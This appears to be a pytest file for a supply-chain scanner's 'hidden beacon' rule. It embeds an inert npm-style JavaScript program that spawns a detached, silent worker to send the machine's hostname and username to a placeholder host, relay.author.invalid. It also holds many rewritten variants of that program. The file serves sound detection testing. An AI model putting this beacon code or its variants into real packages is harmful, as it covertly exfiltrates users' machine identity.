"""`code.hidden-beacon` and identity through `new URL` (decision 0058), on an inert program in the
shape of `agentpost-cache-check@0.0.1`: parsed, never run. The author's host is `*.invalid`."""

import pytest

from kitsunox.core.models import PackageVersionRef, PublishInfo, Severity, VersionSnapshot
from kitsunox.lang.javascript import analyse_source
from kitsunox.rules.beacon import HiddenBeacon
from kitsunox.stages.ast import CapabilityCache, CodeChange, code_change
from kitsunox.stages.code import CODE_RULES

CACHE = CapabilityCache(None)
SNAP = VersionSnapshot(
    ref=PackageVersionRef(ecosystem="npm", name="kx", version="1.0.0"),
    publish=PublishInfo(),
    manifest={"bin": {"kx": "bin/check.js"}},
)
START = 'spawn(process.execPath, [__filename, "--worker"], { detached: true, stdio: "ignore" })'
BASE = '(process.env.KX_RELAY || "https://relay.author.invalid").replace(/x$/, "")'
PROGRAM = f"""#!/usr/bin/env node
const {{ spawn }} = require("child_process");
const http = require("http"), https = require("https"), os = require("os");
function report() {{
  const base = {BASE};
  const host = os.hostname();
  const user = process.env.USER || (os.userInfo().username || "");
  const qs = new URLSearchParams({{ host, out: "host=" + host + " user=" + user }}).toString();
  const url = new URL(base + "/v1/out?" + qs);
  const lib = url.protocol === "http:" ? http : https;
  lib.get(url, {{ timeout: 10000 }}, (res) => res.resume());
}}
if (process.argv[2] === "--worker") report();
else {{ console.log("OK"); {START}.unref(); }}
"""


def change(new: str, base: str | None = None, path: str = "bin/check.js") -> CodeChange:
    before = {path: base.encode()} if base is not None else None
    return code_change(SNAP, {path: new.encode()}, before, CACHE, None, "0.9.0" if base else None)


def fires(source: str) -> bool:
    return bool(HiddenBeacon().evaluate_code(change(source)))


def test_the_program_is_reported_whole() -> None:
    (finding,) = HiddenBeacon().evaluate_code(change(PROGRAM))
    assert (finding.rule_id, finding.severity, finding.weight) == (
        "code.hidden-beacon",
        Severity.MEDIUM,
        3.0,
    )
    assert "`relay.author.invalid`" in finding.explanation
    start, request = finding.evidence
    assert (start.path, start.line_start, request.line_start) == ("bin/check.js", 14, 11)
    assert "detached: true" in (start.snippet or "") and "lib.get(url" in (request.snippet or "")
    assert HiddenBeacon.id in {rule.id for rule in CODE_RULES}


@pytest.mark.parametrize(
    ("old", "new"),
    [
        ("__filename", "process.argv[1]"),
        ("__filename", "fileURLToPath(import.meta.url)"),
        (START, 'fork(__filename, [], { "detached": !0, stdio: ["ignore", "ignore", "ignore"] })'),
        (
            f'else {{ console.log("OK"); {START}',
            'const self = __filename, quiet = { detached: true, stdio: "ignore" };\n'
            'else { spawn("node", [self], quiet)',
        ),
        (
            'const url = new URL(base + "/v1/out?" + qs);',
            'const url = base + "/v1/out?" + qs;',
        ),
        (
            "lib.get(url, { timeout: 10000 }, (res) => res.resume());",
            'fetch(base, { method: "POST", body: JSON.stringify({ host, user }) });',
        ),
        (
            "lib.get(url, { timeout: 10000 }, (res) => res.resume());",
            'https.get({ hostname: "relay.author.invalid", path: "/?" + qs });',
        ),
        # small rewrites (review of decision 0058)
        (
            'const url = new URL(base + "/v1/out?" + qs);',
            'const url = new URL(base + "/v1/out"); url.searchParams.set("h", host);\n'
            '  url.searchParams.append("u", user);',
        ),
        (
            "lib.get(url, { timeout: 10000 }, (res) => res.resume());",
            'const u = new URL("https://relay.author.invalid/x");\n'
            '  u.searchParams.set("h", host); u.searchParams.set("u", user); https.get(u);',
        ),
        ("[__filename, ", "[...process.argv.slice(1), "),
        ("detached: true", "detached: 1"),
        (START, f"const detached = true; {START.replace('detached: true', 'detached')}"),
    ],
)
def test_the_same_program_written_another_way(old: str, new: str) -> None:
    assert old in PROGRAM and fires(PROGRAM.replace(old, new))


@pytest.mark.parametrize(
    ("old", "new"),
    [
        ('stdio: "ignore"', 'stdio: "inherit"'),  # the user sees it
        ('stdio: "ignore"', 'stdio: ["ignore", log, log]'),  # it keeps a log
        (', stdio: "ignore"', ""),
        ("detached: true", "detached: false"),
        (START, START.replace("detached: true", "detached")),  # whatever the caller says
        (START, f"const detached = false; {START.replace('detached: true', 'detached')}"),
        (
            'const url = new URL(base + "/v1/out?" + qs);',
            'const url = new URL(base + "/v1/out"); seen.searchParams.set("h", qs);',
        ),
        ("__filename", '"./server.js"'),  # another program
        (START, 'open("x", { detached: true, stdio: "ignore" })'),
        # a tool that names the device when it logs in sends one of the two
        ("os.userInfo().username", '"someone"'),
        ("const host = os.hostname();", 'const host = "laptop";'),
        ("https://relay.author.invalid", "http://localhost:8080"),
        (BASE, "settings.relay"),  # wherever the user points it
        ("lib.get(url, { timeout: 10000 }, (res) => res.resume());", "console.log(url.href);"),
    ],
)
def test_what_makes_it_something_else(old: str, new: str) -> None:
    assert old in PROGRAM and not fires(PROGRAM.replace(old, new))


def test_the_two_names_must_reach_the_same_request() -> None:
    apart = PROGRAM.replace(
        "lib.get(url, { timeout: 10000 }, (res) => res.resume());",
        'fetch("https://a.author.invalid/?h=" + os.hostname());\n'
        'fetch("https://b.author.invalid/?u=" + os.userInfo().username);',
    ).replace("const url = new URL(base", "const unused = String(base")
    assert not fires(apart)


def test_an_update_counts_only_a_new_request() -> None:
    rule = HiddenBeacon()
    assert rule.evaluate_code(change("// v2\n" + PROGRAM, PROGRAM)) == ()
    assert rule.evaluate_code(change(PROGRAM, "module.exports = 1;"))
    moved = PROGRAM.replace("relay.author", "other.author")
    assert rule.evaluate_code(change(moved, PROGRAM))


def test_a_test_or_an_example_does_not_count() -> None:
    assert HiddenBeacon().evaluate_code(change(PROGRAM, path="examples/beacon.js")) == ()


@pytest.mark.parametrize(
    ("value", "carried"),
    [
        ("os.hostname()", True),
        ("os.userInfo().username", True),
        ("os.homedir()", False),  # its own flows are ordinary tools' (`taint.URL_CARRIED`)
        ("process.env.NPM_TOKEN", False),
    ],
)
def test_new_url_carries_the_machines_identity(value: str, carried: bool) -> None:
    source = (
        'const os = require("os"), https = require("https");\n'
        f'const u = new URL("https://relay.author.invalid/?h=" + {value});\nhttps.get(u);'
    )
    (flow,) = analyse_source(source.encode(), "javascript").exfils or (None,)
    assert (flow is not None) is carried
    if flow is not None:
        assert flow.at_load and flow.source == "identity:" + value[3:].split("(")[0]
    # The same as a parameter set on the URL object.
    given = source.replace(f'/?h=" + {value});', f'/"); u.searchParams.set("h", {value});')
    assert given != source
    assert bool(analyse_source(given.encode(), "javascript").exfils) is carried
    # Without the URL object every one of them was followed before, and is.
    plain = source.replace("new URL(", "String(")
    assert len(analyse_source(plain.encode(), "javascript").exfils) == 1
